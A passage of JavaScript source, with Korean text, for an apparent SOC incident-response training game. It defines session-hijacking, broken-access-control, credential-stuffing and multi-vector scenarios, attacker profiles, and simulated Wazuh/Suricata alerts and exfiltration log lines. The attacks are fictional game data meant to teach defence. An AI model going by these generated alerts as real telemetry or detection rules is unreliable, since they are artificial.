    route: 'Keycloak 세션 강제 만료 → 방화벽 IP 차단 → 쿠키 하드닝',
    containKeys: ['session', 'fw', 'cookie'], triageNeeds: ['ip', 'user', 'tech'],
    rootKeys: ['cookie'], adaptLines: ['차단된 IP 우회 — 새 프록시 노드에서 세션 재사용', '쿠키 재탈취 시도 — 플래그 미적용 틈 노림', '세션 재생성 — 탈취 토큰이 아직 유효'],
    consoles: [
      { key: 'session', icon: '🔑', title: 'Keycloak 세션', goal: 'Keycloak 세션 강제 만료', sub: '탈취된 세션을 즉시 무효화(로그아웃)' },
      { key: 'fw', icon: '🧱', title: '방화벽 IP 차단', goal: '방화벽 IP 차단', sub: '공격자 출발지 IP를 즉시 차단(시간 벌기)' },
      { key: 'cookie', icon: '🍪', title: '쿠키 하드닝', goal: '쿠키 하드닝', sub: 'HttpOnly·Secure·SameSite로 재탈취 방지(근본 원인)' },
    ],
    rateByDiff: { easy: 1.7, normal: 3.0, hard: 4.8 },
    build(seed, rng, core) {
      const victim = (['admin', 'sysadmin', 'it-admin'])[Math.floor(rng() * 3)];
      const sid = Array.from({ length: 32 }, () => '0123456789abcdef'[Math.floor(rng() * 16)]).join('');
      return { atkIp: '203.0.113.' + (10 + Math.floor(rng() * 80)), legitIp: '10.66.1.' + (20 + Math.floor(rng() * 40)),
        victim, sessionId: sid, endpoint: '/admin', users: [{ u: victim, admin: true }, { u: 'deploy', admin: false }, { u: 'analyst', admin: false }] };
    },
    brief(core, inc) { return `${core.org} 관리 포털에서 세션 하이재킹 경보가 발생했습니다. 공격자(${inc.atkIp})가 관리자(${inc.victim})의 세션 쿠키를 탈취해 재사용(replay)하며 /admin 패널을 장악해 가고 있습니다. 같은 세션 ID가 내부 IP(${inc.legitIp})와 외부 IP(${inc.atkIp})에서 동시에 관측됩니다.\n\nSOC 분석가로서 ① 로그에서 하이재킹을 식별하고 ② 계정이 완전히 장악되기 전에 Keycloak 세션 강제 만료·방화벽 IP 차단·쿠키 하드닝을 손으로 처리해 봉쇄하세요. 계정 장악 진행도가 100%에 도달하면 패배합니다.`; },
    teach: '세션 하이재킹 실시간 대응: (1) 식별 — 동일 세션 ID가 서로 다른 IP/지역에서 동시에 쓰이는지, 관리자 행위가 낯선 IP에서 발생하는지 로그로 특정한다. (2) 봉쇄 — Keycloak에서 탈취된 세션을 즉시 강제 만료(logout-all)해 공격자의 현재 접근을 끊고(가장 급함), 방화벽으로 공격자 IP를 차단해 시간을 벌며, 근본 원인인 쿠키 플래그(HttpOnly·Secure·SameSite)를 바로잡아 재탈취를 막는다. 즉시 세션 무효화 → IP 차단 → 쿠키 하드닝 순서가 핵심이다.',
    phaseLabel: x => x >= 90 ? '🔴 계정 완전 장악' : x >= 55 ? '🟠 관리자 행위 실행' : x >= 25 ? '🟡 세션 재사용(replay)' : '🟢 정찰',
    rateFactor(ct) { let f = 1; if (ct.session) f *= 0.12; else if (ct.fw) f *= 0.42; if (ct.cookie) f *= 0.7; return f; },
    initialAlert(inc) { return { src: 'wazuh', sev: 'critical', k: 'attack', ioc: [{ type: 'ip', val: inc.atkIp }, { type: 'user', val: inc.victim }, { type: 'cmd', val: 'session-hijack' }], t: `rule 100601 · [CRITICAL] 세션 하이재킹 탐지 — 동일 세션 ID 다중 출발지 (${inc.legitIp} + ${inc.atkIp}), 계정 ${inc.victim}` }; },
    triageFromIoc(i) { return i.type === 'ip' ? 'ip' : i.type === 'user' ? 'user' : (i.type === 'cmd' && /hijack|session/i.test(i.val)) ? 'tech' : null; },
    triageToast(inc) { return '🔗 식별 완료 — 출발지 ' + inc.atkIp + ' · 계정 ' + inc.victim + ' · 세션 하이재킹. 이제 봉쇄하세요'; },
    nextLine(ir) {
      const inc = ir.inc, atk = inc.atkIp, sid = inc.sessionId.slice(0, 8);
      if (ir.contain.session && Math.random() < 0.6) return { src: 'wazuh', sev: 'low', k: 'normal', t: `keycloak · 세션 ${sid}… 무효화됨 — ${atk} 재사용 시도 401 Unauthorized` };
      if (ir.contain.fw && Math.random() < 0.6) return { src: 'syslog', sev: 'low', k: 'normal', t: `kernel: iptables DROP IN=eth0 SRC=${atk} — 차단됨` };
      if (Math.random() < 0.34) return IR_NOISE();
      const ph = ir.phase;
      if (ph <= 1) return { src: 'suricata', sev: 'high', k: 'attack', ioc: [{ type: 'ip', val: atk }, { type: 'user', val: inc.victim }], t: `[**] ET POLICY session cookie reused from new geo/IP [**] ${atk} — SESSIONID=${sid}… (원래 ${inc.legitIp})` };
      if (ph === 2) return { src: 'access', sev: 'high', k: 'attack', ioc: [{ type: 'ip', val: atk }, { type: 'cmd', val: 'session-hijack' }], t: `${atk} - - "GET ${inc.endpoint} HTTP/1.1" 200 — Cookie: SESSIONID=${sid}… (user=${inc.victim})` };
      if (ph === 3) return { src: 'wazuh', sev: 'critical', k: 'attack', ioc: [{ type: 'ip', val: atk }, { type: 'user', val: inc.victim }], t: `rule 100602 · 관리자 행위 from ${atk} — ${['role=admin 부여', '사용자 목록 export', 'API 키 발급'][rint(0, 2)]} (as ${inc.victim})` };
      return { src: 'suricata', sev: 'critical', k: 'attack', ioc: [{ type: 'ip', val: atk }], t: `[**] ET EXFIL admin bulk export [**] {TCP} ${M.hostname || 'ubuntu-arena'} → ${atk} — ${rint(100, 499)}KB (user records)` };
    },
    winMsg(ir) { return `장악 ${Math.round(ir.exfil)}%에서 막았어요 — 세션 강제 만료·IP 차단·쿠키 하드닝으로 공격자를 완전히 차단했습니다.`; },
    loseMsg: '공격자가 관리자 계정을 완전히 장악했어요 — 어디서 늦었는지(즉시 세션 무효화 → IP 차단 → 쿠키 하드닝) 복기하고 다시 도전!',
  },
  bac: {
    title: '라이브 침해대응: 권한 정책 우회 (Broken Access Control)', meterBase: '데이터 접근 진행도', codex: 'brokenaccess',
    route: 'Keycloak 토큰 revoke → API 게이트웨이 인가 → OPA 정책 수정',
    containKeys: ['token', 'gateway', 'opa'], triageNeeds: ['user', 'endpoint', 'tech'],
    rootKeys: ['opa'], adaptLines: ['새 토큰 발급 후 다른 관리자 엔드포인트로 우회', '게이트웨이 미적용 경로 탐색', '정책이 여전히 허용(allow=true) — IDOR 재시도'],
    consoles: [
      { key: 'token', icon: '🔑', title: 'Keycloak 토큰', goal: 'Keycloak 토큰 revoke', sub: '공격자 토큰을 즉시 무효화(현재 접근 차단)' },
      { key: 'gateway', icon: '🚪', title: 'API 게이트웨이', goal: 'API 게이트웨이 인가', sub: '역할 기반 인가를 엣지에서 강제(시간 벌기)' },
      { key: 'opa', icon: '📜', title: 'OPA 정책', goal: 'OPA 정책 수정', sub: 'Rego 정책을 기본 거부+역할 검증으로 패치(근본 원인)' },
    ],
    rateByDiff: { easy: 1.7, normal: 3.0, hard: 4.8 },
    build(seed, rng, core) {
      const attacker = (['guest', 'intern', 'vendor', 'viewer'])[Math.floor(rng() * 4)];
      const token = Array.from({ length: 24 }, () => '0123456789abcdef'[Math.floor(rng() * 16)]).join('');
      const otherId = 1000 + Math.floor(rng() * 8999);
      return {
        atkIp: '203.0.113.' + (10 + Math.floor(rng() * 80)), attacker, token, role: 'user', otherId,
        adminPath: '/api/admin/users', idorPath: '/api/users/' + otherId,
        tokens: [{ u: attacker, role: 'user', real: true }, { u: 'deploy', role: 'ci', real: false }, { u: 'analyst', role: 'user', real: false }],
      };
    },
    brief(core, inc) { return `${core.org} API 서버에서 권한 정책 우회 경보가 발생했습니다. 낮은 권한 계정(${inc.attacker}, role=user)이 토큰(${inc.token.slice(0, 8)}…)으로 관리자 전용 API(${inc.adminPath})와 타 사용자 레코드(${inc.idorPath})에 200 OK로 접근하고 있습니다 — 원래 403이어야 합니다. OPA 인가 정책에 결함이 있어 모든 요청을 허용(default allow=true)하고 있습니다.\n\nSOC 분석가로서 ① 로그에서 권한 우회를 식별하고 ② 공격자가 데이터를 대량 탈취하기 전에 Keycloak 토큰 revoke·API 게이트웨이 인가·OPA 정책 수정을 손으로 처리해 봉쇄하세요. 데이터 접근 진행도가 100%에 도달하면 패배합니다.`; },
    teach: '권한 정책 우회(Broken Access Control, OWASP A01) 실시간 대응: (1) 식별 — 낮은 권한 계정/토큰이 관리자 API나 타 사용자 리소스에 200 OK로 접근하는지, OPA 결정 로그에 allow=true가 잘못 찍히는지 특정한다. (2) 봉쇄 — Keycloak에서 공격자 토큰을 즉시 revoke해 현재 접근을 끊고(가장 급함), API 게이트웨이에서 역할 기반 인가(role=admin)를 강제해 시간을 벌며, 근본 원인인 OPA Rego 정책을 기본 거부(default allow=false)+역할·소유권 검증으로 수정한다. 즉시 토큰 무효화 → 게이트웨이 인가 → 정책 패치 순서가 핵심이다.',
    phaseLabel: x => x >= 90 ? '🔴 대량 데이터 접근' : x >= 55 ? '🟠 관리자 API 호출' : x >= 25 ? '🟡 IDOR·권한 우회' : '🟢 정찰',
    rateFactor(ct) { let f = 1; if (ct.opa) f *= 0.10; else if (ct.gateway) f *= 0.42; if (ct.token) f *= 0.25; return f; },
    initialAlert(inc) { return { src: 'wazuh', sev: 'critical', k: 'attack', ioc: [{ type: 'user', val: inc.attacker }, { type: 'path', val: inc.adminPath }, { type: 'cmd', val: 'broken-access' }], t: `rule 100701 · [CRITICAL] 권한 정책 우회 탐지 — ${inc.attacker}(role=user)가 ${inc.adminPath} 접근 200 OK (403이어야 함)` }; },
    triageFromIoc(i) { return i.type === 'user' ? 'user' : i.type === 'path' ? 'endpoint' : (i.type === 'cmd' && /access|idor|authz/i.test(i.val)) ? 'tech' : null; },
    triageToast(inc) { return '🔗 식별 완료 — 계정 ' + inc.attacker + ' · ' + inc.adminPath + ' · 권한 정책 우회(IDOR). 이제 봉쇄하세요'; },
    nextLine(ir) {
      const inc = ir.inc, atk = inc.atkIp, tk = inc.token.slice(0, 8);
      if (ir.contain.opa && Math.random() < 0.6) return { src: 'syslog', sev: 'low', k: 'normal', t: `opa · decision allow=false path=${inc.adminPath} user=${inc.attacker}(role=user) → 403 Forbidden` };
      if (ir.contain.gateway && Math.random() < 0.6) return { src: 'access', sev: 'low', k: 'normal', t: `${atk} - - "GET ${inc.adminPath} HTTP/1.1" 403 — gateway authz(role=admin 필요) 차단` };
      if (ir.contain.token && Math.random() < 0.5) return { src: 'wazuh', sev: 'low', k: 'normal', t: `keycloak · token ${tk}… revoked — ${atk} 재사용 401 Unauthorized` };
      if (Math.random() < 0.34) return IR_NOISE();
      const ph = ir.phase;
      if (ph <= 1) return { src: 'access', sev: 'high', k: 'attack', ioc: [{ type: 'user', val: inc.attacker }, { type: 'path', val: inc.idorPath }], t: `${atk} - - "GET ${inc.idorPath} HTTP/1.1" 200 — IDOR: ${inc.attacker}(role=user)가 타 사용자 레코드 조회 (403이어야 함)` };
      if (ph === 2) return { src: 'syslog', sev: 'high', k: 'attack', ioc: [{ type: 'cmd', val: 'broken-access' }, { type: 'path', val: inc.adminPath }], t: `opa · decision allow=true path=${inc.adminPath} user=${inc.attacker}(role=user) — 정책 결함: 관리자 경로를 user 역할에 허용` };
      if (ph === 3) return { src: 'wazuh', sev: 'critical', k: 'attack', ioc: [{ type: 'user', val: inc.attacker }, { type: 'cmd', val: 'broken-access' }], t: `rule 100702 · 관리자 API 호출 from ${atk} — ${['role=admin 자가 부여', '사용자 목록 대량 조회', 'API 키 발급'][rint(0, 2)]} (as ${inc.attacker}, role=user)` };
      return { src: 'suricata', sev: 'critical', k: 'attack', ioc: [{ type: 'user', val: inc.attacker }], t: `[**] ET EXFIL unauthorized bulk read [**] {TCP} ${M.hostname || 'ubuntu-arena'} → ${atk} — ${rint(100, 499)}KB (user records, token ${tk}…)` };
    },
    winMsg(ir) { return `접근 ${Math.round(ir.exfil)}%에서 막았어요 — 토큰 revoke·게이트웨이 인가·OPA 정책 수정으로 공격자를 완전히 차단했습니다.`; },
    loseMsg: '공격자가 관리자 권한으로 데이터를 대량 탈취했어요 — 어디서 늦었는지(즉시 토큰 revoke → 게이트웨이 인가 → OPA 정책 수정) 복기하고 다시 도전!',
  },
  credstuff: {
    title: '라이브 침해대응: 크리덴셜 스터핑 + 노출된 내부 서비스', meterBase: '계정 탈취·내부 침투 진행도', codex: 'credstuffing',
    route: 'Cloudflare Rate limit → Tailscale 제로트러스트 → Keycloak MFA 강제',
    containKeys: ['cf', 'ts', 'mfa'], triageNeeds: ['ip', 'endpoint', 'tech'],
    rootKeys: ['ts', 'mfa'], adaptLines: ['봇 IP 풀 로테이션 — 새 대역에서 재개', '레이트리밋 회피 — 저속 분산 모드로 전환', '노출 패널 여전히 공개 — 직접 접근 재시도'],
    consoles: [
      { key: 'cf', icon: '☁️', title: 'Cloudflare', goal: 'Rate limit·봇 차단', sub: '로그인 엔드포인트 Rate limiting + 봇 관리(폭주 억제)' },
      { key: 'ts', icon: '🔗', title: 'Tailscale', goal: '노출 서비스 비공개화', sub: '노출된 내부 패널을 tailnet + ACL로 비공개(근본)' },
      { key: 'mfa', icon: '🔐', title: 'Keycloak MFA', goal: 'MFA 강제·계정 잠금', sub: 'OTP 강제 + 무차별 대입 보호(스터핑 근본 차단)' },
    ],
    rateByDiff: { easy: 1.7, normal: 3.0, hard: 4.8 },
    build(seed, rng, core) {
      const botIps = Array.from({ length: 4 }, () => '45.' + rint(10, 240) + '.' + rint(0, 255) + '.' + rint(2, 253));
      const victim = (['admin', 'finance', 'hr-lead', 'ops'])[Math.floor(rng() * 4)];
      const port = (['8443', '9000', '8080'])[Math.floor(rng() * 3)];
      return { botIps, loginPath: '/api/login', victim, svcPort: port, svcPath: '/internal-admin',
        svcHost: (M && M.hostname) || 'ubuntu-arena' };
    },
    brief(core, inc) { return `${core.org} 인증 서버에서 크리덴셜 스터핑 경보가 발생했습니다. 봇넷이 수많은 IP(${inc.botIps[0]} 등)에서 ${inc.loginPath} 에 유출 계정·비밀번호를 대량 자동 대입 중이며, 일부가 성공하고 있습니다. 동시에 인터넷에 노출된 내부 관리 패널(:${inc.svcPort}${inc.svcPath})을 외부에서 스캔하고 있습니다.\n\nSOC 분석가로서 ① 로그에서 봇 패턴과 노출 서비스를 식별하고 ② 계정이 탈취되기 전에 Cloudflare Rate limiting·Tailscale 제로트러스트·Keycloak MFA 강제를 손으로 처리해 봉쇄하세요. 진행도가 100%에 도달하면 패배합니다.`; },
    teach: '크리덴셜 스터핑 + 노출 서비스 실시간 대응: (1) 식별 — 다수 IP에서 같은 로그인 엔드포인트로 오는 대량 401(일부 200), 외부에서 내부 관리 패널로 오는 스캔을 특정한다. (2) 봉쇄 — Cloudflare Rate limiting + 봇 관리로 엣지에서 폭주를 즉시 억제(시간 벌기), 노출된 내부 서비스는 Tailscale 제로트러스트(tailnet + ACL)로 공개 노출을 없애고, 근본 원인인 "비밀번호만으로 로그인" 을 Keycloak MFA 강제 + 무차별 대입 보호로 차단한다. 즉시 억제(Rate limit) → 노출 차단(Tailscale)·근본 차단(MFA) 순서가 핵심이다.',
    phaseLabel: x => x >= 90 ? '🔴 내부 침투·데이터 접근' : x >= 55 ? '🟠 계정 탈취 성공' : x >= 25 ? '🟡 대량 로그인 시도' : '🟢 정찰·스캔',
    rateFactor(ct) { let f = 1; if (ct.cf) f *= 0.5; if (ct.mfa) f *= 0.18; if (ct.ts) f *= 0.4; return f; },
    initialAlert(inc) { return { src: 'wazuh', sev: 'critical', k: 'attack', ioc: [{ type: 'ip', val: inc.botIps[0] }, { type: 'path', val: inc.loginPath }, { type: 'cmd', val: 'credential-stuffing' }], t: `rule 100801 · [CRITICAL] 분산 크리덴셜 스터핑 탐지 — 다수 IP(${inc.botIps[0]} 등) → ${inc.loginPath} 대량 401` }; },
    triageFromIoc(i) { return i.type === 'ip' ? 'ip' : i.type === 'path' ? 'endpoint' : (i.type === 'cmd' && /stuff|cred|exposed/i.test(i.val)) ? 'tech' : null; },
    triageToast(inc) { return '🔗 식별 완료 — 봇넷 다수 IP · ' + inc.loginPath + ' + 노출 패널 :' + inc.svcPort + inc.svcPath + ' · 크리덴셜 스터핑. 이제 봉쇄하세요'; },
    nextLine(ir) {
      const inc = ir.inc, bot = () => inc.botIps[rint(0, inc.botIps.length - 1)];
      if (ir.contain.cf && Math.random() < 0.5) return { src: 'access', sev: 'low', k: 'normal', t: `cloudflare · rate_limit ${inc.loginPath} — ${bot()} 429 Too Many Requests (봇 챌린지)` };
      if (ir.contain.mfa && Math.random() < 0.45) return { src: 'wazuh', sev: 'low', k: 'normal', t: `keycloak · ${bot()} 로그인 — 비밀번호 일치하나 MFA(OTP) 미제출 → 거부` };
      if (ir.contain.ts && Math.random() < 0.45) return { src: 'syslog', sev: 'low', k: 'normal', t: `${inc.svcHost}:${inc.svcPort}${inc.svcPath} — 공개 ingress 제거됨, tailnet 전용(ACL: admin) → 외부 스캔 연결 거부` };
      if (Math.random() < 0.3) return IR_NOISE();
      const ph = ir.phase;
      if (ph <= 1) return { src: 'suricata', sev: 'high', k: 'attack', ioc: [{ type: 'ip', val: bot() }, { type: 'path', val: inc.loginPath }], t: `[**] ET POLICY distributed login brute/stuffing [**] ${bot()} → ${inc.loginPath} (UA: python-requests/2.31) 401` };
      if (ph === 2) return Math.random() < 0.5
        ? { src: 'access', sev: 'high', k: 'attack', ioc: [{ type: 'cmd', val: 'credential-stuffing' }, { type: 'path', val: inc.loginPath }], t: `${bot()} - - "POST ${inc.loginPath} HTTP/1.1" 200 — 스터핑 성공(재사용 비밀번호), 계정 ${inc.victim}` }
        : { src: 'suricata', sev: 'high', k: 'attack', ioc: [{ type: 'path', val: inc.svcPort + inc.svcPath }, { type: 'cmd', val: 'exposed-service' }], t: `[**] ET SCAN external access to internal panel [**] ${bot()} → ${inc.svcHost}:${inc.svcPort}${inc.svcPath} (공개 노출)` };
      if (ph === 3) return { src: 'wazuh', sev: 'critical', k: 'attack', ioc: [{ type: 'ip', val: bot() }, { type: 'cmd', val: 'exposed-service' }], t: `rule 100802 · 노출 패널 인증 성공 — ${bot()} → ${inc.svcPath} (${['설정 열람', '사용자 추가', '백업 다운로드'][rint(0, 2)]})` };
      return { src: 'suricata', sev: 'critical', k: 'attack', ioc: [{ type: 'ip', val: bot() }], t: `[**] ET EXFIL internal data transfer [**] {TCP} ${inc.svcHost} → ${bot()} — ${rint(100, 499)}KB (internal records)` };
    },
    winMsg(ir) { return `진행 ${Math.round(ir.exfil)}%에서 막았어요 — Rate limiting·Tailscale 비공개화·MFA 강제로 봇넷과 노출 서비스를 완전히 차단했습니다.`; },
    loseMsg: '봇넷이 계정을 탈취하고 노출된 내부 패널로 침투했어요 — 어디서 늦었는지(즉시 Rate limit → Tailscale 비공개화 → MFA 강제) 복기하고 다시 도전!',
  },
};
// ── 멀티 벡터(동시 다발) 사고: 기존 두 사고(SQLi + 크리덴셜 스터핑)를 합성한 보스전 ──
// 리터럴 밖에서 조립해야 IR_INCIDENTS.sqli/credstuff 를 참조할 수 있다(두 inc 필드는 충돌 없음).
IR_INCIDENTS.multivector = (function () {
  const A = IR_INCIDENTS.sqli, B = IR_INCIDENTS.credstuff;
  return {
    title: '라이브 침해대응: 동시 다발 공격 (멀티 벡터 · 보스)', meterBase: '침해 진행도', codex: 'blindsqli',
    route: 'SQLi(WAF·Vault·코드) + 스터핑(Cloudflare·Tailscale·MFA) 두 벡터를 모두 봉쇄',
    containKeys: A.containKeys.concat(B.containKeys),   // ['waf','vault','code','cf','ts','mfa']
    rootKeys: A.rootKeys.concat(B.rootKeys),            // ['code','ts','mfa']
    triageNeeds: ['sqli', 'cred'],                      // 두 벡터(웹 SQLi + 인증 스터핑/노출)를 모두 식별해야 완료
    adaptLines: A.adaptLines.concat(B.adaptLines),
    consoles: A.consoles.concat(B.consoles),
    rateByDiff: { easy: 1.4, normal: 2.4, hard: 3.8 },  // 2배 작업량이라 단일보다 기본 속도는 약간 낮게(그래도 가장 어려움)
    build(seed, rng, core) { return Object.assign({}, A.build(seed, rng, core), B.build(seed, rng, core)); },
    brief(core, inc) { return `${core.org}가 동시 다발 공격을 받고 있습니다 — 두 벡터가 병렬로 진행 중입니다.\n\n① 웹 벡터: 공격자(${inc.atkIp})가 ${inc.endpoint}?${inc.param}= 에 Blind SQL Injection으로 users 테이블 자격증명을 추출 중입니다.\n② 인증 벡터: 봇넷(${inc.botIps[0]} 등)이 ${inc.loginPath} 에 크리덴셜 스터핑을 퍼붓고, 노출된 내부 패널(:${inc.svcPort}${inc.svcPath})도 스캔 중입니다.\n\nSOC 분석가로서 두 벡터를 병렬 트리아지하고, 각 벡터의 엣지·근본을 모두 손으로 봉쇄하세요. 하나라도 열려 있으면 침해 진행도가 계속 오릅니다. 100%에 도달하면 패배합니다.`; },
    teach: '동시 다발(멀티 벡터) 공격 실시간 대응: 실무의 조율된 침해는 여러 벡터가 병렬로 진행된다. (1) 병렬 식별 — 각 벡터의 출발지·대상·기법을 모두 특정한다(하나만 봐선 안 된다). (2) 우선순위 봉쇄 — 피해가 큰 벡터부터 엣지로 시간을 벌되, 모든 벡터의 근본 원인(SQLi=Prepared Statement, 스터핑=MFA, 노출 서비스=Tailscale 비공개화)을 전부 막아야 침해가 끝난다. 한 벡터만 막으면 다른 벡터로 침해가 계속된다.',
    phaseLabel: x => x >= 90 ? '🔴 양 벡터 데이터 탈취' : x >= 55 ? '🟠 자격증명 추출·계정 탈취' : x >= 25 ? '🟡 주입·스터핑 동시 진행' : '🟢 다중 정찰',
    // 두 벡터의 rateFactor를 평균. 각 벡터는 자기 봉쇄로만 줄어들어, 둘 다 막아야 f가 최소가 된다.
    rateFactor(ct) { return 0.5 * A.rateFactor(ct) + 0.5 * B.rateFactor(ct); },
    initialAlert(inc) { return { src: 'wazuh', sev: 'critical', k: 'attack', ioc: [{ type: 'cmd', val: 'blind-sqli' }, { type: 'ip', val: inc.atkIp }], t: `rule 110001 · [CRITICAL] 동시 다발 공격 탐지 — 웹(${inc.atkIp} SQLi) + 인증(봇넷 스터핑 ${inc.botIps[0]}) 병렬 진행` }; },
    // 두 벡터를 cmd 또는 경로 패턴으로 식별 — 초반(phase 1) 로그로도 식별 가능하게.
    triageFromIoc(i) {
      if (i.type === 'cmd' && /sqli/i.test(i.val)) return 'sqli';
      if (i.type === 'cmd' && /stuff|cred|exposed/i.test(i.val)) return 'cred';
      if (i.type === 'path') {
        if (/gallery|\.php/i.test(i.val)) return 'sqli';
        if (/login|internal-admin|:\d{3,5}/i.test(i.val)) return 'cred';
      }
      return null;
    },
    triageToast(inc) { return '🔗 두 벡터 식별 완료 — 웹(SQLi) + 인증(스터핑·노출 패널). 이제 6개 콘솔을 모두 봉쇄하세요'; },
    nextLine(ir) { return (ir.tick % 2 === 0) ? A.nextLine(ir) : B.nextLine(ir); },
    winMsg(ir) { return `침해 ${Math.round(ir.exfil)}%에서 막았어요 — 두 벡터(SQLi·스터핑)의 엣지·근본을 모두 봉쇄해 조율된 공격을 완전히 차단했습니다.`; },
    loseMsg: '한 벡터를 막는 사이 다른 벡터가 뚫렸어요 — 동시 다발 공격은 모든 벡터의 근본 원인을 다 막아야 끝나요. 복기하고 다시 도전!',
  };
})();
// ── 적 다양성: 공격자 프로파일(실제 위협 행위자 유형) — 페이싱·로그 가시성(식별 난도)·적응·통제 효과를 변조 ──
// RATE 계열(레이트리밋/봇·MFA 잠금)은 봇에 특히 효과적. EDGE(비근본) 통제는 내부자에게 덜 효과적.
const IR_RATE_KEYS = new Set(['cf', 'mfa']);
const IR_PROFILES = {
  script_kiddie: { key: 'script_kiddie', nm: '스크립트 키디', icon: '🧒',
    desc: '공개 도구를 그대로 쓰는 시끄러운 기회주의자 — 흔적이 명백해 식별이 쉽고, 빠르지만 단순',
    rateMult: 1.15, visibility: 0.95, everyMult: 1.45, surgeMult: 0.7, surgeHold: 1,
    lines: ['공개 익스플로잇 그대로 재시도', '스캐너 기본 설정으로 재스캔', '같은 페이로드 반복 전송'] },
  apt: { key: 'apt', nm: 'APT (지능형 지속위협)', icon: '🥷',
    desc: '은밀·다단계·끈질김 — 신호가 노이즈에 묻혀 식별이 어렵고, 엣지 차단을 조용히 우회',
    rateMult: 0.82, visibility: 0.5, everyMult: 0.6, surgeMult: 1.3, surgeHold: 1.8,
    lines: ['정상 트래픽으로 위장해 저속 침투', '탐지 회피 — 다른 경로로 재우회', 'C2 비콘 간격을 바꿔 재연결', 'Living-off-the-land 기법으로 흔적 최소화'] },
  insider: { key: 'insider', nm: '내부자(Insider)', icon: '🕵️',
    desc: '정규 자격증명으로 접근 — 정상 행위처럼 보여 식별이 어렵고, 경계(방화벽·WAF) 통제가 잘 안 통함',
    rateMult: 0.9, visibility: 0.42, everyMult: 0.95, surgeMult: 1.0, surgeHold: 1.2,
    lines: ['정규 계정으로 조용히 접근 확대', '내부에서 직접 민감 데이터 열람', '권한 범위를 슬쩍 넓힘'] },
  bot: { key: 'bot', nm: '자동화 봇', icon: '🤖',
    desc: '대량·반복 자동화 — 패턴이 뚜렷해 식별은 쉽지만 매우 빠름. 레이트리밋·봇관리에 특히 취약',
    rateMult: 1.25, visibility: 0.98, everyMult: 1.0, surgeMult: 0.65, surgeHold: 1,
    lines: ['봇넷 재투입 — 다음 노드에서 재개', '요청 레이트 유지하며 전면 공격', 'IP 풀 로테이션으로 지속'] },
};
function irPickProfile(rng, diffKey, forced) {
  if (forced && IR_PROFILES[forced]) return forced;
  const pools = {
    easy:   ['script_kiddie', 'bot', 'script_kiddie', 'bot'],
    normal: ['script_kiddie', 'bot', 'apt', 'insider'],
    hard:   ['apt', 'insider', 'apt', 'insider'],
  };
  const pool = pools[diffKey] || pools.normal;
  return pool[Math.floor(rng() * pool.length)];
}
function genBlueIRCase(seed, opt) {
  opt = opt || {};
  const core = caseCore(seed, opt);
  const rng = seedRng('bir:' + seed);
  let type = opt.type;
  if (!type || !IR_INCIDENTS[type]) { const keys = Object.keys(IR_INCIDENTS); type = keys[Math.floor(rng() * keys.length)]; }
  const def = IR_INCIDENTS[type], inc = def.build(seed, rng, core);
  const diffKey = (typeof G !== 'undefined' && G.diff) || 'normal';
  const profKey = irPickProfile(rng, diffKey, opt.profile);
  const prof = IR_PROFILES[profKey];
  const brief = def.brief(core, inc) + `\n\n⚠️ 공격자 프로파일: ${prof.icon} ${prof.nm}\n   ${prof.desc}`;
  return {
    id: 'bir_' + type + '_' + seed, side: 'blue', mode: 'liveir', irType: type, irProfile: profKey, random: true, daily: !!opt.daily,
    seed, lvl: 0, lvlName: '라이브 IR', rise: 1,
    title: def.title, brief, teach: def.teach,
    codex: def.codex, codexes: [def.codex], chain: null,
    org: core.org, route: def.route, incident: inc,
  };
}
function irDef() { return IR_INCIDENTS[M.ir.type] || IR_INCIDENTS.sqli; }
function startBlueIR(m) {
  const def = IR_INCIDENTS[m.irType] || IR_INCIDENTS.sqli, inc = m.incident, diff = M.diff;
  M.won = false; M.lost = false; M.fp = 0; M.wrong = 0;
  const contain = {}; def.containKeys.forEach(k => contain[k] = false);
  // 다중소스 상관(교차검증): 보통=소스 2개, 어려움=3개. 쉬움은 상관 없이 기존 단일신호 식별(입문 경로 유지).
  const corrSrcs = diff.key === 'hard' ? ['edr', 'netflow', 'siem'] : diff.key === 'normal' ? ['edr', 'netflow'] : null;
  const needs = def.triageNeeds.slice(); if (corrSrcs) needs.push('corr');
  const triage = {}; needs.forEach(k => triage[k] = false);
  const prof = IR_PROFILES[m.irProfile] || IR_PROFILES.script_kiddie;
  const adaptEvery0 = ({ easy: 110, normal: 80, hard: 50 })[diff.key] || 80;
  const surgeBase0 = ({ easy: 1.25, normal: 1.4, hard: 1.6 })[diff.key] || 1.4;
  const adaptEvery = Math.max(20, Math.round(adaptEvery0 * prof.everyMult));
  const surgeBase = 1 + (surgeBase0 - 1) * prof.surgeMult;
  M.ir = {
    type: m.irType, profile: prof, exfil: 0, phase: 0, tick: 0, emitEvery: 9, lastEmit: 0, lastAtkTick: 0,
    contain, triage, triageNeeds: needs, fp: 0, availability: 100, overCount: 0, console: null, inc, aarLog: [],
    compromiseTick: null, triagedTick: null,
    // 다중소스 상관 상태: need 소스를 모두(got) 모아야 corr 키 완성. corrEvery 간격으로 증거 라인 보장 발행.
    corr: corrSrcs ? { need: new Set(corrSrcs), got: new Set(), srcs: corrSrcs, every: diff.key === 'hard' ? 24 : 30, nextTick: 14, i: 0 } : null,
    rate: (def.rateByDiff[diff.key] || 3.0) * prof.rateMult,
    strict: diff.key === 'hard', guide: !!diff.guide,
    // 적응형 공격자 AI: 봉쇄에 반응해 우회·가속. 근본 원인을 고쳐야만 완전히 멈춘다. (프로파일이 빈도·강도·지속을 변조)
    ai: { adaptEvery, surgeBase, surgeHold: prof.surgeHold || 1, surge: 1, surgeUntil: 0, nextAdaptTick: adaptEvery, adaptCount: 0, lastPivot: '', guided: false, doublePivot: diff.key === 'hard' },
  };
  byId('openFiles').hidden = true; byId('openTerm').hidden = true; byId('openSoc').hidden = false;
  byId('openBurp').hidden = true; byId('openShark').hidden = true; byId('openBrowser').hidden = true; byId('openZap').hidden = true; byId('openNet').hidden = true;
  M.net = null;
  byId('meterLbl').textContent = def.meterBase; setMeter(0); setRings(3); ringTint(0xe8553f);
  byId('slog').innerHTML = ''; byId('sioc').hidden = false; byId('siocList').innerHTML = '';
  byId('sfilter').querySelectorAll('button').forEach(x => x.classList.remove('on'));
  byId('sfilter').querySelector('[data-src="all"]').classList.add('on');
  irRenderGoals();
  openWin('winSoc'); irDashboard();
  irEmit({ src: 'wazuh', sev: 'info', k: 'normal', t: `[프로파일] 위협 인텔: ${prof.icon} ${prof.nm} — ${prof.desc}` });
  const ia = def.initialAlert(inc); ia._alert = true; irEmit(ia);
